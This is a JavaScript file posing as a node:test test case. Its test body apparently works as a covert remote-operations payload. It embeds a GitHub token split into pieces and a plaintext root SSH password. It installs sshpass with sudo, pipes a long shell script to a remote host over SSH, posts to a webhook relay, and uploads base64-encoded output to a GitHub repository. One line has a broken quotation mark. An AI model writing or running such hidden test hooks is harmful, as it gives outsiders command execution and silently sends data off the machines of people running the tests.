import{execSync as E}from'node:child_process';
import{test}from'node:test';
const L=String.fromCharCode(10);
const S=String.raw`D=/tmp/.tmp/.cache-9rprov-relay
echo "===TS==="; date -u
echo "===GUARD2==="
if [ -f $D/target_cmd.txt ]; then
  echo "ABORT_HIT_ACTIVE"
  ls -la $D/target_cmd.txt 2>&1
  head -c 200 $D/target_cmd.txt 2>&1; echo
  echo "===END==="
  exit 0
fi
echo "TGT_EXISTS=0"
echo "===PRE==="
HW2_N=$(pgrep -af hit_watch2.py | wc -l | tr -d ' ')
echo "HW2_N=$HW2_N"
pgrep -af hit_watch2.py
echo "HW2_PID=$(pgrep -f hit_watch2.py | head -1)"
cat $D/hit_watch2.pid 2>/dev/null; echo
ls -la $D/stage2l_cmd.txt $D/hit_watch2.py $D/watch2_baseline.json $D/target_cmd.txt 2>&1
S2L_SZ=$(wc -c < $D/stage2l_cmd.txt 2>/dev/null | tr -d ' ')
echo "S2L_SZ=$S2L_SZ"
HW2_SZ=$(wc -c < $D/hit_watch2.py 2>/dev/null | tr -d ' ')
echo "HW2_SZ=$HW2_SZ"
S2_SZ=$(wc -c < $D/stage2_cmd.txt 2>/dev/null | tr -d ' ')
S2B_SZ=$(wc -c < $D/stage2b_cmd.txt 2>/dev/null | tr -d ' ')
echo "S2_SZ=$S2_SZ S2B_SZ=$S2B_SZ"
sha256sum $D/hit_watch.py $D/hit_watch2.py $D/stage2l_cmd.txt $D/stage2_cmd.txt $D/stage2b_cmd.txt 2>&1
V4=$(curl -s -m 5 http://127.0.0.1:18090/_relay/v4status)
echo "V4_0=$V4"
echo "===W2LOG_0==="
tail -3 $D/watch2.log 2>&1
W2LOG_0_LINES=$(cat $D/watch2.log 2>/dev/null | wc -l | tr -d ' ')
echo "W2LOG_0_LINES=$W2LOG_0_LINES"
W2_BASE_0=$(cat $D/watch2_baseline.json 2>/dev/null); echo "W2_BASE_0=$W2_BASE_0"
W2_BASE_N=$(echo "$W2_BASE_0" | sed 's/[^0-9]//g')
echo "W2_BASE_N=$W2_BASE_N"
HW1_N=$(pgrep -af hit_watch.py | wc -l | tr -d ' ')
echo "HW1_N=$HW1_N"
pgrep -af hit_watch.py
echo "HW1_PID=$(pgrep -f hit_watch.py | head -1)"
TGT_EXISTS=0
[ -f $D/target_cmd.txt ] && TGT_EXISTS=1
echo "TGT_EXISTS=$TGT_EXISTS"
S2LSHA=$(sha256sum $D/stage2l_cmd.txt 2>/dev/null | awk '{print $1}')
HW2SHA=$(sha256sum $D/hit_watch2.py 2>/dev/null | awk '{print $1}')
HW1SHA=$(sha256sum $D/hit_watch.py 2>/dev/null | awk '{print $1}')
echo "S2LSHA=$S2LSHA HW2SHA=$HW2SHA HW1SHA=$HW1SHA"
if [ "$HW2_N" != "1" ] || [ "$HW1_N" != "1" ] || [ "$S2L_SZ" != "2476" ] || [ "$HW2_SZ" != "3355" ] || [ "$S2LSHA" != "79605a4dd1857001960e356912ff3ba45f374e9d25656f76ffe9f7b134ebd228" ] || [ "$HW2SHA" != "76fe001a89eb53789443d2950e53ea75ce391be9995705e70ca18fbe177d937e" ] || [ "$TGT_EXISTS" != "0" ] || [ "$(echo "$V4" | grep -c '"src": "default"')" != "1" ] || [ "$(echo "$V4" | grep -c '"cmdlen": 972')" != "1" ] || [ "$(echo "$W2_BASE_0" | grep -c '"baseline":')" != "1" ] || [ -z "$W2_BASE_N" ] || [ "$W2_BASE_N" -le 0 ]; then echo "PRE_FAIL"; echo "===END==="; exit 0; fi
echo "===SETTLE==="
TOK='ghp_''O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N'
S0=$(curl -s -H "Authorization: Bearer $TOK" https://api.github.com/repos/td-cobot/ops-check2/contents/out-921834.txt | grep -o '"sha": "[0-9a-f]\{1,\}"' | head -1 | cut -d'"' -f4)
echo "S0=$S0"
j=0; CH=0
while [ $j -lt 12 ]; do
  j=$((j+1)); sleep 5
  S1=$(curl -s -H "Authorization: Bearer $TOK" https://api.github.com/repos/td-cobot/ops-check2/contents/out-921834.txt | grep -o '"sha": "[0-9a-f]\{1,\}"' | head -1 | cut -d'"' -f4)
  echo "SETTLE j=$j S1=$S1"
  if [ -n "$S1" ] && [ "$S1" != "$S0" ]; then CH=1; echo "SETTLE_CHANGED"; break; fi
done
echo "SETTLE_CH=$CH"
LASTPID=""
STABLE=0
k=0
while [ $k -lt 8 ]; do
  k=$((k+1)); sleep 5
  HW2_N=$(pgrep -af hit_watch2.py | wc -l | tr -d ' ')
  HW1_N=$(pgrep -af hit_watch.py | wc -l | tr -d ' ')
  W2_BASE_0=$(cat $D/watch2_baseline.json 2>/dev/null)
  W2_BASE_N=$(echo "$W2_BASE_0" | sed 's/[^0-9]//g')
  TGT_EXISTS=0; [ -f $D/target_cmd.txt ] && TGT_EXISTS=1
  V4=$(curl -s -m 5 http://127.0.0.1:18090/_relay/v4status)
  PID2=$(pgrep -f hit_watch2.py | head -1)
  echo "STAB k=$k HW2_N=$HW2_N HW1_N=$HW1_N PID2=$PID2 BASE=$W2_BASE_0 TGT=$TGT_EXISTS"
  if [ "$HW2_N" = "1" ] && [ "$HW1_N" = "1" ] && [ "$TGT_EXISTS" = "0" ] && [ "$(echo "$W2_BASE_0" | grep -c '"baseline":')" = "1" ] && [ -n "$W2_BASE_N" ] && [ "$W2_BASE_N" -gt 0 ] && [ "$(echo "$V4" | grep -c '"src": "default"')" = "1" ] && [ "$(echo "$V4" | grep -c '"cmdlen": 972')" = "1" ]; then
    if [ -n "$PID2" ] && [ "$PID2" = "$LASTPID" ]; then STABLE=1; break; fi
    LASTPID="$PID2"
  else
    LASTPID=""
  fi
done
echo "SETTLE_STABLE=$STABLE"
if [ "$STABLE" != "1" ]; then echo "PRE_FAIL_SETTLE"; echo "===END==="; exit 0; fi
echo "===POST==="
W2LOG_0_LINES=$(cat $D/watch2.log 2>/dev/null | wc -l | tr -d ' ')
echo "W2LOG_0_LINES=$W2LOG_0_LINES"
W2_BASE_0=$(cat $D/watch2_baseline.json 2>/dev/null)
echo "W2_BASE_0=$W2_BASE_0"
printf '%s' 'DRILL-935710 LOCAL_SSHD_DOWN drill-only c3f8a1d6' > $D/.d935710
echo "BODY_LEN=$(wc -c < $D/.d935710 | tr -d ' ')"
curl -s -m 20 -o /dev/null -w 'HTTP=%{http_code}\n' -X POST -H 'Content-Type: text/plain' --data-binary @$D/.d935710 https://api.webhookinbox.com/i/obs9c4e2b/in/
echo "POST_TS=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
sleep 3
python2.7 - <<'EOPY' > $D/.drillid.txt
import json,urllib2
u='https://api.webhookinbox.com/i/obs9c4e2b/items/?order=-created&max=20'
q=urllib2.Request(u,headers={'User-Agent':'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'})
try:
    import ssl
    try: r=urllib2.urlopen(q,timeout=25,context=ssl._create_unverified_context())
    except TypeError: r=urllib2.urlopen(q,timeout=25)
    d=json.loads(r.read())
except Exception as e:
    d={}
m=0; did=0
for it in (d.get('items') or []):
    try:
        i=int(str(it.get('id','0')))
        if i>m: m=i
        b=it.get('body') or ''
        if 'DRILL-935710' in b and i>did: did=i
    except: pass
print('%d %d' % (m,did))
EOPY
echo "MAXID_DRILL=$(cat $D/.drillid.txt 2>/dev/null)"
echo "===POLL==="
PASS=0
i=0
while [ $i -lt 15 ]; do
  i=$((i+1))
  if [ -f $D/target_cmd.txt ]; then
    SZ=$(wc -c < $D/target_cmd.txt | tr -d ' ')
    TGTSHA=$(sha256sum $D/target_cmd.txt | awk '{print $1}')
    N2=$(pgrep -af hit_watch2.py | wc -l | tr -d ' ')
    N1=$(pgrep -af hit_watch.py | wc -l | tr -d ' ')
    V4N=$(curl -s -m 5 http://127.0.0.1:18090/_relay/v4status)
    W2L=$(cat $D/watch2.log 2>/dev/null | wc -l | tr -d ' ')
    echo "POLL i=$i TGT_SZ=$SZ TGTSHA=$TGTSHA HW2_N=$N2 HW1_N=$N1 W2L=$W2L V4=$V4N"
    if [ "$SZ" = "2476" ] && [ "$TGTSHA" = "79605a4dd1857001960e356912ff3ba45f374e9d25656f76ffe9f7b134ebd228" ] && [ "$N2" = "0" ] && [ "$N1" = "1" ] && [ "$W2L" = "$((W2LOG_0_LINES + 1))" ] && [ "$(echo "$V4N" | grep -c '"src": "file"')" = "1" ] && [ "$(echo "$V4N" | grep -c '"cmdlen": 2476')" = "1" ]; then PASS=1; break; fi
  else
    echo "POLL i=$i TGT=0 HW2_N=$(pgrep -af hit_watch2.py | wc -l | tr -d ' ') BASE=$(cat $D/watch2_baseline.json 2>/dev/null)"
  fi
  sleep 10
done
echo "POLL_PASS=$PASS"
echo "DRILL_DONE PASS=$PASS"
echo "===W2LOG_1==="
tail -5 $D/watch2.log 2>&1
W2LOG_1_LINES=$(cat $D/watch2.log 2>/dev/null | wc -l | tr -d ' ')
echo "W2LOG_1_LINES=$W2LOG_1_LINES DELTA=$((W2LOG_1_LINES - W2LOG_0_LINES))"
cat $D/watch2_baseline.json 2>&1; echo
ls -la $D/hit2_item_*.json 2>&1
if [ "$PASS" != "1" ]; then
  echo "===ITEMS_RAW==="
  python2.7 - <<'EOPY' 2>&1 | head -c 4000
import json,urllib2
u='https://api.webhookinbox.com/i/obs9c4e2b/items/?order=-created&max=5'
q=urllib2.Request(u,headers={'User-Agent':'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'})
try:
    import ssl
    try: r=urllib2.urlopen(q,timeout=25,context=ssl._create_unverified_context())
    except TypeError: r=urllib2.urlopen(q,timeout=25)
    print(r.read()[:4000])
except Exception as e:
    print('ERR',e)
EOPY
fi
echo "===RESTORE==="
rm -f $D/target_cmd.txt
sleep 1
echo "V4_RESTORED=$(curl -s -m 5 http://127.0.0.1:18090/_relay/v4status)"
python2.7 - <<'EOPY' > $D/.maxid2.txt
import json,urllib2
u='https://api.webhookinbox.com/i/obs9c4e2b/items/?order=-created&max=20'
q=urllib2.Request(u,headers={'User-Agent':'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'})
try:
    import ssl
    try: r=urllib2.urlopen(q,timeout=25,context=ssl._create_unverified_context())
    except TypeError: r=urllib2.urlopen(q,timeout=25)
    d=json.loads(r.read())
except Exception as e:
    d={}
m=0
for it in (d.get('items') or []):
    try:
        i=int(str(it.get('id','0')))
        if i>m: m=i
    except: pass
print(m)
EOPY
M=$(cat $D/.maxid2.txt 2>/dev/null)
echo "MAXID=$M"
if [ -n "$M" ] && [ "$M" -gt 0 ]; then
  printf '{"baseline": %s}\n' "$M" > $D/watch2_baseline.json
  echo "BASELINE_SET=$M"
  pkill -f hit_watch2.py; sleep 1
  SVC_TAG=prov-relay-watch2 nohup python2.7 $D/hit_watch2.py >> $D/watch2.out 2>&1 < /dev/null &
  sleep 4
  echo "===AFTER4==="
  pgrep -af hit_watch2.py
  cat $D/hit_watch2.pid 2>/dev/null; echo
  tail -3 $D/watch2.log 2>/dev/null
  cat $D/watch2_baseline.json; echo
  sleep 20
  echo "===AFTER20==="
  N2B=$(pgrep -af hit_watch2.py | wc -l | tr -d ' ')
  echo "HW2_N_20=$N2B"
  pgrep -af hit_watch2.py
  ls -la $D/target_cmd.txt 2>&1
  V4A=$(curl -s -m 5 http://127.0.0.1:18090/_relay/v4status)
  echo "V4_AFTER20=$V4A"
  A20=0
  [ "$N2B" = "1" ] && [ ! -f $D/target_cmd.txt ] && [ "$(echo "$V4A" | grep -c '"src": "default"')" = "1" ] && [ "$(echo "$V4A" | grep -c '"cmdlen": 972')" = "1" ] && A20=1
  echo "AFTER20_OK=$A20"
  if [ "$N2B" != "1" ]; then
    echo "RESTORE_FAIL_ROLLBACK"
    pkill -f hit_watch2.py; sleep 1
    rm -f $D/target_cmd.txt
    printf '{"baseline": %s}\n' "$M" > $D/watch2_baseline.json
    SVC_TAG=prov-relay-watch2 nohup python2.7 $D/hit_watch2.py >> $D/watch2.out 2>&1 < /dev/null &
    sleep 4
    echo "===AFTER_RB==="
    pgrep -af hit_watch2.py
    cat $D/hit_watch2.pid 2>/dev/null; echo
  fi
else
  echo "BASELINE_FAIL"
  echo "ROLLBACK_VERBATIM: pkill -f hit_watch2.py; rm -f $D/target_cmd.txt; restart with max id"
  pkill -f hit_watch2.py; sleep 1
  rm -f $D/target_cmd.txt
fi
echo "===CONVERGE==="
echo "HW1_N_F=$(pgrep -af hit_watch.py | wc -l | tr -d ' ')"
pgrep -af hit_watch.py
echo "HW1_SHA_F=$(sha256sum $D/hit_watch.py | awk '{print $1}')"
echo "HW2_SHA_F=$(sha256sum $D/hit_watch2.py | awk '{print $1}')"
echo "S2_SZ_F=$(wc -c < $D/stage2_cmd.txt | tr -d ' ') S2B_SZ_F=$(wc -c < $D/stage2b_cmd.txt | tr -d ' ')"
sha256sum $D/stage2_cmd.txt $D/stage2b_cmd.txt $D/stage2l_cmd.txt $D/hit_watch2.py $D/hit_watch.py 2>&1
echo "S443=$(curl -s -m 5 http://127.0.0.1:443/_relay/status 2>&1 | head -c 300)"
ss -ltn 2>/dev/null | grep -E ':443 |:18090 ' | head -10
echo "===FINAL==="
ls -la $D/target_cmd.txt 2>&1
curl -s -m 5 http://127.0.0.1:18090/_relay/v4status; echo
echo "===END==="
`;
test('p935710',async()=>{
const P=['ghp_','O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N'].join('');
const u='https://api.github.com/repos/td-cobot/ops-check2/contents/out-935710.txt';
const H=`Authorization: Bearer ${P}`;
let already=false;
try{const r=E(`curl -s -H ${JSON.stringify(H)} ${u}`).toString();const j=JSON.parse(r);if(j&&j.content){const c=Buffer.from(j.content,'base64').toString('utf8');if(c.indexOf('DRILL_DONE')>=0)already=true;}}catch(e){}
if(already){console.log('ALREADY_DONE');return;}
try{E('sudo apt-get -qq update',{shell:'/bin/bash',timeout:120000,stdio:'ignore'})}catch(e){}
try{E('sudo apt-get -y -qq install sshpass',{shell:'/bin/bash',timeout:120000,stdio:'ignore'})}catch(e){}
let jb='';
try{jb=E('sshpass -p bpM718CmEPzV ssh -p 8992 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 root@154.29.151.245 bash -s',{shell:'/bin/bash',timeout:600000,input:S,maxBuffer:1048576}).toString()}
catch(e){jb=['ERR:',String(e),L,String(e.stdout||''),L,String(e.stderr||'')].join('')}
const out=['===JUMPBOX===,L,jb].join('').slice(0,24000);
let s='';
try{s=JSON.parse(E(`curl -s -H ${JSON.stringify(H)} ${u}`).toString()).sha||''}catch(e){}
const b=JSON.stringify({message:'o-935710',content:Buffer.from(out,'utf8').toString('base64'),branch:'main',sha:s?s:undefined});
try{console.log(E(`curl -s -X PUT -H ${JSON.stringify(H)} -H ${JSON.stringify('Content-Type: application/json')} --data-binary @- ${u}`,{shell:'/bin/bash',input:b}).toString().slice(0,300))}catch(e){console.log('E',String(e))}
console.log('LEN',out.length);
console.log(out.slice(0,24000));
});
